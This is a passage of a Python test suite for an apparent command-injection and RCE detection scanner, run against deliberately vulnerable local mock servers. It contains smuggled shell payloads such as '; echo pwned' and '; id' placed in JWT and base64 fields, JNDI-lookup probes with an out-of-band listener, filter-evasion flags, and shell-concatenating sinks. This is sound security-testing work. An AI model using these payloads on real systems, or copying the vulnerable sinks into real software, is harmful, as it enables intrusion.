            return 200, f"<html><body>{banner}<p>No results</p></body></html>"

        results = self._run(route)
        self.assertNotIn("syntax-sink", {r["verdict"] for r in results},
                         "drift was read as a differential")
        self.assertIn("did not hold still", results[0]["detail"])

    def test_a_differential_that_does_not_reproduce_is_not_a_finding(self):
        """The screen is not the claim. This target partitions the forms once
        and then answers everything alike, which is what a one-off wobble looks
        like from here."""
        state = {"n": 0}

        def route(method, path, params, headers, body):
            value = params.get("q", "")
            state["n"] += 1
            if value.startswith("rcekit-"):
                return 200, "<html><body><p>No results</p></body></html>"
            # Only the first group's malformed sendings error; the confirming
            # round sees a uniform target.
            if state["n"] <= 5 and self._malformed(value):
                return 500, "<html><body><h1>Internal Server Error</h1></body></html>"
            return 200, "<html><body><p>No results</p></body></html>"

        results = self._run(route, probe_depth="quick")
        self.assertNotIn("syntax-sink", {r["verdict"] for r in results},
                         "a differential was claimed from one round")
        self.assertTrue(
            any("did not reproduce" in r["detail"] or "not sent" in r["detail"]
                or "not in the same way twice" in r["detail"] for r in results),
            f"details were {[r['detail'][:70] for r in results]}")

    # -- the shape of the probe set ------------------------------------------

    def test_the_bare_form_has_no_broken_twin_and_is_not_sent(self):
        """`eval`'s bare `a*b` form has no delimiter to break, so it is not part
        of this differential at all rather than being given a fabricated twin."""
        import random as _random

        method = rcekit.SyntaxDifferential(self.gen, {"probe_depth": "full"})
        probes = method.build_probes(self.rec, _random.Random(3))
        self.assertEqual(len(probes), 24, "four probes per form, six forms")
        self.assertEqual({p.carrier for p in probes},
                         {"${}", "{{}}", "#{}", "%{}", "<%= %>", "@()"})
        for probe in probes:
            self.assertTrue(
                any(delim in probe.payload for delim in ("${", "{{", "#{", "%{", "<%=", "@(")),
                f"a probe carries no delimiter at all: {probe.payload!r}")

    def test_an_escaped_delimiter_is_transport_and_not_a_voided_pair(self):
        """A context has two parts doing different things.

        The prefix and suffix are text the sink concatenates; the escape is how
        the value survives the trip, and the consumer undoes it before any
        template parser sees it. Judging survival on the escaped payload voided
        `<%= %>` in the `xml` context -- `&lt;%=` is not `<%=` to a string
        search -- and dropped a form that was perfectly testable."""
        method = rcekit.SyntaxDifferential(self.gen, {"probe_depth": "full"})
        xml = make_record(environment="unix", context="xml")
        for name, valid, broken, closer in method._FORMS:
            with self.subTest(form=name):
                self.assertTrue(
                    method._pair_survives(xml, valid, broken, closer),
                    f"{name} was voided in the xml context by its own escaping")
        # And the one pair a *structural* suffix really does repair still is.
        subshell = make_record(environment="unix", context="shell_subshell")
        voided = [name for name, valid, broken, closer in method._FORMS
                  if not method._pair_survives(subshell, valid, broken, closer)]
        self.assertEqual(voided, [self.REPAIRED[0]])

    def test_a_form_reached_through_an_xml_body_still_confirms(self):
        """End to end: the target decodes the entities, as an XML consumer
        does, and rejects malformed ERB."""
        import html as _html

        def route(method, path, params, headers, body):
            value = _html.unescape(params.get("q", ""))
            if value.startswith("rcekit-"):
                return 200, "<html><body><p>No results</p></body></html>"
            if self._malformed(value):
                return 500, "<html><body><h1>Internal Server Error</h1></body></html>"
            return 200, "<html><body><p>No results</p></body></html>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [make_record(environment="unix", context="xml")],
                url=f"{base}/x?q=FUZZ", methods=["syntax"], config={}, timeout=15)
        self.assertTrue(results)
        self.assertIn("<%= %>", {r["detail"].split(":")[0] for r in results},
                      "the ERB form was dropped from an xml context")
        self.assertEqual({r["verdict"] for r in results}, {"syntax-sink"},
                         f"verdicts were {[r['verdict'] for r in results]}")
        self.assertNotIn("xml", " ".join(self.gen.untested_notes),
                         "a form was reported untested in a context that carries it; the "
                         "subshell carrier in the same sweep legitimately voids one")

    def test_quick_narrows_the_forms_and_not_the_guards(self):
        import random as _random

        method = rcekit.SyntaxDifferential(self.gen, {"probe_depth": "quick"})
        probes = method.build_probes(self.rec, _random.Random(3))
        self.assertEqual(len(probes), 12)
        self.assertEqual(sorted({p.phase.split("/", 1)[1] for p in probes}),
                         ["broken", "broken_again", "valid", "valid_again"])

    def test_the_second_round_is_spent_only_where_the_screen_said_something(self):
        clean = {"n": 0}

        def route(method, path, params, headers, body):
            clean["n"] += 1
            return 200, "<html><body><p>No results</p></body></html>"

        results = self._run(route, probe_depth="quick")
        # Four probes per form and nothing more: one row per form, and the
        # confirming round is spent on none of them. Stated against the row
        # count rather than a constant, because a run sweeps one carrier per
        # context the ladder names and that is not this test's subject.
        self.assertEqual(self.gen.delivered_probes, 4 * len(results),
                         "a confirming round went out on a target that screened clean")

    # -- where it sits -------------------------------------------------------

    def test_it_never_outranks_execution_and_always_outranks_negative(self):
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "syntax-sink"}, {"verdict": "executed"}]), "executed")
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "syntax-sink"}, {"verdict": "negative"}]), "syntax-sink")
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "syntax-sink"}, {"verdict": "evaluation-sink"}]),
            "evaluation-sink",
            "an evaluator consuming the input is a stronger answer to the same "
            "question than a parser reading its syntax")

    def test_it_reports_no_candidate_tier(self):
        """It is a measurement of what the target did, named for that, so it
        does not touch the one verdict reserved for a candidate -- see
        MethodSafetyRungTestCase."""
        self.assertEqual(rcekit.SyntaxDifferential.also_reports, ())
        self.assertNotEqual(rcekit.SyntaxDifferential.tier, "needs-review")


class RefusedButLandedTestCase(unittest.TestCase):
    """A refusal that did not prevent the effect.

    The run already had every input to this statement and reported none of it:
    a probe answered 4xx where the payload-free control got through, and a
    method confirmed anyway on a channel other than that response -- the
    read-back fetch, the listener, the observed endpoint. Whatever refused the
    request is therefore applied after the effect, or outside its transaction,
    which for a defender is the difference between a rule that protects
    something and a rule that answers.

    The condition that keeps it honest is the channel. An application that
    answers 4xx from its own error path with the computed value in its body is
    the commonest shape this could fire on, and there is no filter there to say
    anything about -- so that case keeps its finding, as it already did, and
    gets no line about a refusal. The test for it is below and it is the
    important one.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    # -- the read-back channel -----------------------------------------------

    def _writing_target(self, writedir, execute):
        """A sink that runs what it is given and *then* answers 403.

        The read-back handler is a different request and answers 200, which is
        the whole point: the effect is observable where the refusal is not.
        """
        import os

        def route(method, path, params, headers, body):
            if path == "/download":
                served = params.get("f", "")
                if served and os.path.exists(served):
                    with open(served) as handle:
                        return 200, handle.read()
                return 200, "no such export"
            value = params.get("host", "")
            if value.startswith("rcekit-control"):
                return 200, "ok"
            if execute:
                pipe = sh_popen("echo LOOKUP " + value + " 2>&1")
                pipe.read()
                pipe.close()
            return 403, "<html>403 Forbidden</html>"
        return route

    def _run_file(self, execute):
        writedir = shell_writable_dir()
        with local_target(self._writing_target(writedir, execute)) as base:
            return self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config={"file_write_path": writedir,
                        "file_read_url": base + "/download?f={path_enc}"},
                timeout=15)

    def test_a_write_that_landed_through_a_refused_request_is_reported(self):
        results = self._run_file(execute=True)
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "precondition: the write must confirm through the read-back")
        landed = [r for r in results if r.get("refused_but_landed")]
        self.assertTrue(landed, "the refusal did not prevent the write and nothing said so")
        for row in landed:
            self.assertEqual(row["verdict"], "executed")
            self.assertEqual(row["refused_but_landed"], 403)
        joined = "\n".join(rcekit.refused_but_landed_advice(results))
        self.assertIn("LANDED DESPITE A REFUSED REQUEST", joined)
        self.assertIn("HTTP 403", joined)

    def test_the_run_verdict_is_the_finding_and_never_blocked(self):
        """The guard against the dangerous reading of the same run. `blocked`
        says the sink never saw a payload, and this sink executed one."""
        results = self._run_file(execute=True)
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed")

    def test_a_refused_request_that_landed_nothing_is_just_blocked(self):
        results = self._run_file(execute=False)
        self.assertEqual(rcekit.overall_detection_verdict(results), "blocked",
                         f"verdicts were {[r['verdict'] for r in results]}")
        self.assertFalse([r for r in results if r.get("refused_but_landed")])
        self.assertEqual(rcekit.refused_but_landed_advice(results), [])

    # -- the 4xx that carries the evidence itself ----------------------------

    def test_a_4xx_carrying_the_value_in_its_own_body_is_not_this_finding(self):
        """Post-execution validation, or an error page echoing what it choked
        on. The finding stands -- `_refusal` has guaranteed that for releases --
        but there is nothing here to call a refused effect: the status came from
        the application that executed the payload, and the run never saw a
        filter. Claiming one would be the over-reading this whole block has to
        avoid."""
        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-control"):
                return 200, "ok"
            pipe = sh_popen(value + " 2>&1")
            out = pipe.read()
            pipe.close()
            return (400, f"<html>could not process: {out}</html>")

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=6, timeout=15)
        self.assertIn("executed", {r["verdict"] for r in results},
                      "precondition: the 4xx body carries the computed value")
        self.assertGreater(self.gen.refused_probes, 0,
                           "precondition: the control got through and the probe did not")
        self.assertFalse([r for r in results if r.get("refused_but_landed")],
                         "the evidence was in the refused response itself, so nothing "
                         "here says the refusal failed to prevent anything")
        self.assertEqual(rcekit.refused_but_landed_advice(results), [])

    # -- the listener channel ------------------------------------------------

    def test_a_callback_that_arrived_through_a_refused_request_is_reported(self):
        """The clearest case of the finding, and the one the aggregate path
        could not answer: `lookup` confirms from the listener, so a probe a
        filter refused can still be the one that called back."""
        import re as _re

        listener = rcekit.OOBListener()

        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-control"):
                return 200, "ok"
            match = _re.search(r"jndi:\w+://([^/]+)/", value)
            if match:
                listener.record("dns", "10.0.0.9", match.group(1))
            return 403, "<html>403 Forbidden</html>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [make_record(environment="java", context="raw")],
                url=f"{base}/x?q=FUZZ", methods=["lookup"],
                config={"oob_host": "oob.test", "oob_listener": listener,
                        "oob_wait": 0.3},
                timeout=15)
        self.assertTrue(results, "precondition: the method must build probes")
        landed = [r for r in results if r.get("refused_but_landed")]
        self.assertTrue(landed, "a refused probe resolved the lookup and nothing said so")
        for row in landed:
            self.assertEqual(row["verdict"], "lookup-sink")
            self.assertEqual(row["refused_but_landed"], 403)

    def test_the_aggregate_path_records_the_probes_own_status(self):
        """It wrote a literal `None` while the status sat in the dict the
        refusal check beside it reads from, so three methods reported findings
        with no status at all -- and the refused-but-landed question could not
        be asked on the path where it matters most."""
        listener = rcekit.OOBListener()

        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-control"):
                return 200, "ok"
            return 403, "<html>403 Forbidden</html>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [make_record(environment="java", context="raw")],
                url=f"{base}/x?q=FUZZ", methods=["lookup"],
                config={"oob_host": "oob.test", "oob_listener": listener,
                        "oob_wait": 0.1},
                timeout=15)
        self.assertTrue(results, "precondition: the method must build probes")
        self.assertEqual([r["status"] for r in results], [403] * len(results),
                         "a row from the per-probe branch of the aggregate path must "
                         "carry the status its own probe got")

    # -- the observed channel ------------------------------------------------

    def test_an_upgrade_on_the_observed_channel_reports_it_too(self):
        """The third channel. A refusal answered the injection request and the
        value surfaced on the endpoint the operator pointed at, so the refusal
        did not prevent that either."""
        stash = []

        def route(method, path, params, headers, body):
            if path == "/out":
                return 200, "<html>" + " ".join(stash) + "</html>"
            value = params.get("q", "")
            if value.startswith("rcekit-control"):
                return 200, "ok"
            pipe = sh_popen("echo LOOKUP " + value + " 2>&1")
            stash.append(pipe.read())
            pipe.close()
            return 403, "<html>403 Forbidden</html>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                config={"observe_url": f"{base}/out", "observe_timeout": 0},
                max_payloads=8, timeout=15)
        upgraded = [r for r in results if r.get("observe_status") == "executed"]
        self.assertTrue(upgraded, "precondition: the value must surface on the "
                                  f"observed channel (statuses "
                                  f"{[r.get('observe_status') for r in results]})")
        for row in upgraded:
            self.assertEqual(row["refused_but_landed"], 403)

    # -- where the block is printed ------------------------------------------

    def test_the_block_is_printed_on_a_run_that_confirmed_something(self):
        """Everything this tool says about a refusal lives inside the branch
        that runs when nothing was confirmed, so the one run worth saying this
        about was the run that said nothing. Asserted through the real CLI,
        because where the call sits is the whole of the fix."""
        writedir = shell_writable_dir()
        with local_target(self._writing_target(writedir, execute=True)) as base:
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--verify-url", f"{base}/?host=FUZZ", "--methods", "file",
                 "--file-write-path", writedir,
                 "--file-read-url", base + "/download?f={path_enc}",
                 "--verify-active-risk", "stateful",
                 "--environments", "unix", "--contexts", "raw",
                 "--color", "never"],
                cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=600)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("EXECUTED", result.stdout,
                      "precondition: the run must confirm the write")
        self.assertIn("LANDED DESPITE A REFUSED REQUEST", result.stdout)


class TimeoutAttributionTestCase(unittest.TestCase):
    """A timeout the payload-free control did not share.

    `error` means nothing reached the target, and `VERDICT_MEANING` says so in
    those words. A request that hung because the injected command hung did reach
    it, and reporting that as `error` is the false clean this project guards
    against everywhere else -- arriving by the one route nothing watched.

    What separates the two is a payload-free request sent *immediately after*
    the probe. The run's own control is minutes old by then, so a target that
    fell over in between would otherwise make every probe read as a signal.
    That is the direction these tests push on: three of the eight below exist to
    keep a connectivity problem reading as a connectivity problem.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _hanging_target(self, probe_sleep, control_sleep):
        """A sink that hangs on a payload and answers the control in
        ``control_sleep`` seconds."""
        import time as _time

        def route(method, path, params, headers, body):
            value = params.get("q", "")
            if value.startswith("rcekit-"):
                _time.sleep(control_sleep)
                return 200, "ok"
            _time.sleep(probe_sleep)
            return 200, "ok"
        return route

    def _run(self, probe_sleep, control_sleep, max_payloads=4, timeout=2):
        with local_target(self._hanging_target(probe_sleep, control_sleep)) as base:
            return self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"],
                max_payloads=max_payloads, timeout=timeout)

    def test_a_probe_that_hung_where_the_control_did_not_is_a_candidate(self):
        results = self._run(probe_sleep=6, control_sleep=0)
        self.assertTrue(results, "precondition: probes must have been built")
        self.assertEqual({r["verdict"] for r in results}, {"needs-review"},
                         f"verdicts were {[r['verdict'] for r in results]}")
        self.assertEqual(rcekit.overall_detection_verdict(results), "needs-review",
                         "a run of attributable timeouts still collapsed to error, which "
                         "reads as 'nothing was tested'")
        detail = results[0]["detail"]
        self.assertIn("hung for", detail)
        self.assertIn("answered in", detail)
        self.assertIn("--methods time", detail,
                      "the operator is not told what turns this into a measurement")

    def test_the_contemporaneous_control_costs_one_request_per_timeout(self):
        results = self._run(probe_sleep=6, control_sleep=0)
        self.assertEqual(self.gen.delivered_probes, 2 * len(results),
                         "one payload-free control per timed-out probe, and no more")

    def test_a_control_that_timed_out_too_stays_an_error(self):
        results = self._run(probe_sleep=6, control_sleep=6)
        self.assertEqual({r["verdict"] for r in results}, {"error"},
                         "the target stopped answering anything, which is connectivity "
                         f"and not a signal: {[r['detail'] for r in results]}")

    def test_a_control_that_was_merely_slow_stays_an_error(self):
        """No over-claiming on a target that is slow all round. The comparison
        is an order of magnitude, so a control at half the probe's time is not
        a differential."""
        results = self._run(probe_sleep=6, control_sleep=1)
        self.assertEqual({r["verdict"] for r in results}, {"error"},
                         f"details were {[r['detail'] for r in results]}")

    def test_a_connection_that_failed_fast_is_not_a_timeout(self):
        """A refused connection and an expired timeout both arrive as
        `status is None` with the exception's own words in the body. They are
        told apart by the clock -- a timeout spends its whole budget -- rather
        than by matching the exception text, and nothing is spent asking."""
        results = self.gen.run_detection(
            [self.rec], url="http://127.0.0.1:9/x?q=FUZZ", methods=["reflected"],
            max_payloads=3, timeout=5)
        self.assertTrue(results, "precondition: probes must have been built")
        self.assertEqual({r["verdict"] for r in results}, {"error"})
        self.assertEqual(self.gen.delivered_probes, len(results),
                         "a control was sent for a failure that was never a timeout")

    def test_nothing_is_spent_once_the_budget_is_gone(self):
        results = self._run(probe_sleep=6, control_sleep=0, max_payloads=1)
        self.assertEqual(len(results), 1)
        self.assertEqual(self.gen.delivered_probes, 1,
                         "the extra control was sent past --max-payloads")
        self.assertEqual(results[0]["verdict"], "error",
                         "with no control to difference against, the honest answer is error")

    def test_a_candidate_timeout_does_not_outrank_a_finding(self):
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "needs-review"}, {"verdict": "executed"}]),
            "executed")
        self.assertEqual(
            rcekit.overall_detection_verdict(
                [{"verdict": "needs-review"}, {"verdict": "negative"}]),
            "needs-review")

    # -- the evidence was already in hand ------------------------------------

    def test_the_control_is_not_sent_through_a_delivery_that_stores_it(self):
        """`write`'s injection point is the file's *content*, so a request
        through its delivery is a write -- including a payload-free one.

        Sent before the read-back, the control overwrote the file the probe had
        just stored and the run reported `negative` about an executable upload
        directory. Measured at the time: `--max-payloads 1` left no budget for
        the control and reported `executed`, `--max-payloads 2` let it fire and
        reported `negative`, with the read-back serving `rcekit-after-...`.

        Two things close it and this pins both. The control goes out only for a
        method whose oracle reads it, and the probe's own evidence is read
        before anything further touches the target."""
        import re as _re
        import time as _time

        stored = {"body": ""}

        def route(method, path, params, headers, body):
            if path == "/probe.jsp":
                # "Interprets" the stored file, which is the minimum a target
                # has to do for `write` to reach `executed`.
                served = _re.sub(r"(\d+)\*(\d+)",
                                 lambda m: str(int(m.group(1)) * int(m.group(2))),
                                 stored["body"])
                return 200, served.replace("<%=", "").replace("%>", "")
            stored["body"] = body or ""
            # The store landed; now the response hangs and is cut off.
            _time.sleep(6)
            return 200, "stored"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [make_record(environment="java", context="raw")],
                url=f"{base}/store", methods=["write"], method="POST",
                data="FUZZ", body_location="raw",
                config={"write_read_url": f"{base}/probe.jsp",
                        "write_langs": ("jsp",)},
                max_payloads=2, timeout=2)
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "the file was written and interpreted, and the run reported "
                        f"{[(r['verdict'], r['detail'][:60]) for r in results]}")
        self.assertEqual(self.gen.delivered_probes, len(results),
                         "a payload-free control went out through a delivery that "
                         "stores what it is given")
        self.assertIn("<%=", stored["body"],
                      "the probe's own file is no longer what the target holds")

    def test_a_write_that_landed_while_its_request_hung_still_confirms(self):
        """`file`'s read-back fires whatever the write request answered, so a
        write that landed while its own request hung has its token in hand. The
        status gate used to be read first and reported `error` about a file that
        was on the target and readable."""
        import os
        import time as _time

        writedir = shell_writable_dir()

        def route(method, path, params, headers, body):
            if path == "/download":
                served = params.get("f", "")
                if served and os.path.exists(served):
                    with open(served) as handle:
                        return 200, handle.read()
                return 200, "no such export"
            value = params.get("host", "")
            if value.startswith("rcekit-"):
                return 200, "ok"
            pipe = sh_popen("echo LOOKUP " + value + " 2>&1")
            pipe.read()
            pipe.close()
            # The write has landed; now the request hangs and is cut off.
            _time.sleep(6)
            return 200, "ok"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config={"file_write_path": writedir,
                        "file_read_url": base + "/download?f={path_enc}"},
                max_payloads=4, timeout=2)
        executed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(executed,
                        "the file was written and served back, and the run reported "
                        f"{[r['verdict'] for r in results]}")
        self.assertIn("never answered", executed[0]["detail"],
                      "the evidence line should say the read-back is the whole of it")


class RefusedAdviceTestCase(unittest.TestCase):
    """What a filtered run is told, and what it is no longer told.

    "The target may be patched" reads as a clean bill of health for a target
    that was never reached. The blind-sink list names methods a filter refuses
    the same way. The second-order line said the target *accepted* an input it
    rejected with a 403. None of the three describes what happened.
    """

    def test_it_reports_the_count_and_the_statuses(self):
        joined = "\n".join(rcekit.refused_advice(9, 10, {403: 9}, "none"))
        self.assertIn("9 of 10", joined)
        self.assertIn("HTTP 403 x9", joined)

    def test_a_fully_refused_run_is_told_it_learned_nothing(self):
        joined = "\n".join(rcekit.refused_advice(10, 10, {403: 10}, "none", every=True))
        self.assertIn("says nothing about whether the target is vulnerable", joined)

    def test_a_partly_refused_run_is_not(self):
        # Some probes reached the sink, so the run did learn something.
        joined = "\n".join(rcekit.refused_advice(9, 10, {403: 9}, "none", every=False))
        self.assertNotIn("says nothing about whether the target is vulnerable", joined)

    def test_whether_nothing_reached_the_sink_is_the_verdict_not_a_ratio(self):
        """An aggregate method fires a whole ladder and reports one row, so a
        ratio of refusals to rows says nothing about whether anything got
        through. The run's own verdict is where that is decided."""
        joined = "\n".join(rcekit.refused_advice(5, 5, {403: 5}, "none", every=False))
        self.assertNotIn("says nothing about whether the target is vulnerable", joined,
                         "a ratio was used in place of the run's verdict")

    def test_it_names_the_flags_that_change_the_payload_shape(self):
        joined = "\n".join(rcekit.refused_advice(4, 4, {403: 4}, "none"))
        self.assertIn("--evade low", joined)
        self.assertIn("--separators", joined)

    def test_a_rung_already_in_use_is_not_suggested_again(self):
        joined = "\n".join(rcekit.refused_advice(4, 4, {403: 4}, "low"))
        self.assertNotIn("--evade low", joined)
        self.assertIn("--separators", joined)

    def test_nothing_refused_says_nothing(self):
        self.assertEqual(rcekit.refused_advice(0, 10, {}, "none"), [])


class InjectionPointEnumerationTestCase(unittest.TestCase):
    """Expanding one captured request into every candidate injection point.

    `-p NAME` requires the tester to already know which parameter is the sink.
    Real captures carry ten to forty candidates, and some of the highest-value
    classes inject through a header or a JSON leaf several levels down that no
    top-level parameter name addresses."""

    def setUp(self):
        self.req = parse_raw_request(RAW_CAPTURE)

    def _points(self, **kwargs):
        return rcekit.enumerate_injection_points(self.req, **kwargs)

    def test_every_kind_is_found(self):
        found = {(p.kind, p.name) for p in self._points()}
        self.assertIn(("query", "view"), found)
        self.assertIn(("query", "lang"), found)
        self.assertIn(("json", "user.profile.name"), found)
        self.assertIn(("cookie", "sid"), found)
        self.assertIn(("cookie", "theme"), found)
        self.assertIn(("header", "User-Agent"), found)

    def test_json_leaves_are_addressed_by_path_including_arrays(self):
        names = [p.name for p in self._points() if p.kind == "json"]
        self.assertEqual(names, ["user.profile.name", "tags[0]", "tags[1]"])

    def test_order_is_query_then_body_then_cookies_then_headers(self):
        kinds = [p.kind for p in self._points()]
        self.assertEqual(kinds, sorted(kinds, key=lambda k: rcekit.INJECTION_POINT_KINDS.index(k)))

    def test_high_yield_headers_come_first_and_the_rest_need_thorough(self):
        fast = [p.name for p in self._points() if p.kind == "header"]
        self.assertIn("User-Agent", fast)
        self.assertNotIn("X-Trace-Id", fast, "fast order must not sweep every header")
        thorough = [p.name for p in self._points(thorough=True) if p.kind == "header"]
        self.assertIn("X-Trace-Id", thorough)
        self.assertLess(thorough.index("User-Agent"), thorough.index("X-Trace-Id"))

    def test_connection_level_headers_are_never_candidates(self):
        # Injecting into these changes the request's plumbing rather than
        # testing the application, and the delivery layer rebuilds two of them.
        names = {p.name.lower() for p in self._points(thorough=True) if p.kind == "header"}
        for excluded in ("host", "content-length", "connection", "cookie"):
            self.assertNotIn(excluded, names)

    def test_path_segments_are_opt_in(self):
        self.assertFalse([p for p in self._points() if p.kind == "path"])
        segments = [p for p in self._points(include_path_segments=True) if p.kind == "path"]
        self.assertTrue(segments)

    def test_kinds_can_be_narrowed(self):
        self.assertEqual({p.kind for p in self._points(kinds=("header",))}, {"header"})

    def test_a_form_body_yields_form_points_not_json(self):
        raw = RAW_CAPTURE.split("\r\n\r\n")[0].replace(
            "Content-Type: application/json", "Content-Type: application/x-www-form-urlencoded")
        req = parse_raw_request(raw + "\r\n\r\nuser=ali&role=admin")
        points = rcekit.enumerate_injection_points(req)
        self.assertEqual([p.name for p in points if p.kind == "form"], ["user", "role"])
        self.assertFalse([p for p in points if p.kind == "json"])


RAW_MULTIPART = (
    "POST /upload HTTP/1.1\r\n"
    "Host: target.example\r\n"
    "Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryAbC123\r\n"
    "\r\n"
    "------WebKitFormBoundaryAbC123\r\n"
    'Content-Disposition: form-data; name="user"\r\n'
    "\r\n"
    "alice\r\n"
    "------WebKitFormBoundaryAbC123\r\n"
    'Content-Disposition: form-data; name="avatar"; filename="a.txt"\r\n'
    "Content-Type: text/plain\r\n"
    "\r\n"
    "line one\nline two\r\n"
    "------WebKitFormBoundaryAbC123\r\n"
    'Content-Disposition: form-data; name="note"\r\n'
    "\r\n"
    "hello\r\n"
    "------WebKitFormBoundaryAbC123--\r\n"
)


def _graphql_capture(payload):
    head = ("POST /graphql HTTP/1.1\r\n"
            "Host: target.example\r\n"
            "Content-Type: application/json\r\n\r\n")
    return parse_raw_request(head + json.dumps(payload))


def _json_capture(body):
    head = ("POST /api HTTP/1.1\r\nHost: target.example\r\n"
            "Content-Type: application/json\r\n\r\n")
    return parse_raw_request(head + body)


def _urlencoded_capture(body):
    head = ("POST /api HTTP/1.1\r\nHost: target.example\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n\r\n")
    return parse_raw_request(head + body)


def _b64(text):
    return base64.b64encode(text.encode()).decode()


def _b64u(text):
    return base64.urlsafe_b64encode(text.encode()).decode().rstrip("=")


# A JSON document whose base64url form genuinely contains `-` or `_`, so the two
# alphabets can be told apart. Found by search rather than by eye: those
# characters appear only for particular byte triples, and a fixture that does not
# produce them tests base64 twice while claiming to test both.
_URLSAFE_DOC = '{"d":"a~?>","role":"r"}'


class EncodedBlobTestCase(unittest.TestCase):
    """A session token is one opaque leaf until something decodes it.

    A base64 `state` parameter, JSON in a cookie and a bearer token all carry
    fields the application reads out of them, and the enumerator could name the
    carrier while having no way to reach what was inside.

    The marker cannot go inside the encoded region -- base64 destroys it, so the
    request would go out carrying the blob unchanged and the run would report
    `negative` about a point it never tested. The marker replaces the whole
    carrier value instead, and the payload is put inside the blob at delivery
    time by the location the point names."""

    # -- detection, and what it refuses -------------------------------------

    def test_each_codec_is_recognised(self):
        inner = json.dumps({"user": "ali", "role": "guest"})
        self.assertEqual(rcekit._blob_decode(_b64(inner))[0], "b64")
        urlsafe = base64.urlsafe_b64encode(_URLSAFE_DOC.encode()).decode().rstrip("=")
        self.assertEqual(rcekit._blob_decode(urlsafe)[0], "b64url")
        jwt = _b64u('{"alg":"HS256"}') + "." + _b64u(inner) + ".c2ln"
        self.assertEqual(rcekit._blob_decode(jwt)[0], "jwt")

    def test_the_urlsafe_fixture_really_distinguishes_the_alphabets(self):
        # Guards the fixture, not the code. An earlier version of this test used
        # a document whose base64url happened to contain no `-` or `_`, so it
        # asserted base64url and measured base64.
        encoded = base64.urlsafe_b64encode(_URLSAFE_DOC.encode()).decode().rstrip("=")
        self.assertTrue("-" in encoded or "_" in encoded, encoded)

    def test_what_is_not_a_blob(self):
        inner = json.dumps({"user": "ali", "role": "guest"})
        for label, value in [
                ("base64 of plain text", _b64("hello there friend ok")),
                ("base64 of a bare number", _b64("12345678901234567890")),
                ("base64 of a JSON scalar", _b64('"just a string value"')),
                ("a two-segment token", _b64u('{"alg":"x"}') + "." + _b64u(inner)),
                ("ordinary text", "just-an-ordinary-value"),
                ("JSON that is not encoded", inner),
                ("too short to bother", _b64('{"a":1}')),
                ("empty", ""),
                ("none at all", None)]:
            self.assertIsNone(rcekit._blob_decode(value), label)

    def test_a_scalar_document_is_refused_because_it_has_no_leaf(self):
        # An object or an array has fields to address; `"x"` or `7` does not,
        # and plenty of accidental base64 decodes to one.
        self.assertIsNone(rcekit._blob_decode(_b64("7777777777777777777777")))
        self.assertIsNotNone(rcekit._blob_decode(_b64('["aaaaaaaaaaaaaaaa"]')))

    def test_decoding_never_raises_on_a_capture_it_cannot_read(self):
        for broken in ("=" * 40, "....", "a.b.c", _b64("{")[:20], "A" * 17,
                       chr(0) * 20, "a" * 70000):
            self.assertIsInstance(rcekit._blob_decode(broken), (tuple, type(None)), broken)

    # -- rebuilding ---------------------------------------------------------

    def _spec(self, raw, tokens=("role",)):
        codec, template, prefix, suffix, padded = rcekit._blob_decode(raw)
        return rcekit.BlobSpec(codec, template, tokens, prefix, suffix, padded)

    def test_the_payload_lands_at_the_leaf_inside(self):
        inner = json.dumps({"user": "ali", "role": "guest"})
        rendered = self._spec(_b64(inner)).render("; echo pwned")
        self.assertEqual(json.loads(base64.b64decode(rendered).decode()),
                         {"user": "ali", "role": "; echo pwned"})

    def test_a_jwt_keeps_its_header_and_signature_byte_for_byte(self):
        # The signature is invalid either way; changing the bytes around it
        # would make a rejection say nothing about why.
        inner = json.dumps({"user": "ali", "role": "guest"})
        header, sig = _b64u('{"alg":"HS256"}'), "c2lnbmF0dXJl"
        rendered = self._spec(header + "." + _b64u(inner) + "." + sig).render("; id")
        parts = rendered.split(".")
        self.assertEqual(len(parts), 3)
        self.assertEqual(parts[0], header)
        self.assertEqual(parts[2], sig)
        payload = parts[1] + "=" * (-len(parts[1]) % 4)
        self.assertEqual(json.loads(base64.urlsafe_b64decode(payload).decode())["role"],
                         "; id")

    def test_a_urlsafe_blob_stays_in_the_urlsafe_alphabet(self):
        raw = base64.urlsafe_b64encode(_URLSAFE_DOC.encode()).decode().rstrip("=")
        rendered = self._spec(raw).render("; id")
        self.assertNotIn("+", rendered)
        self.assertNotIn("/", rendered)

    def test_padding_is_carried_the_way_it_was_captured(self):
        inner = json.dumps({"user": "ali", "role": "guest"})
        padded = _b64(inner)
        self.assertTrue(padded.endswith("="), "fixture must be padded")
        self.assertTrue(self._spec(padded).render("x").endswith("="))
        self.assertFalse(self._spec(padded.rstrip("=")).render("x").endswith("="))

    def test_rebuilding_a_leaf_that_is_gone_refuses_rather_than_inventing_it(self):
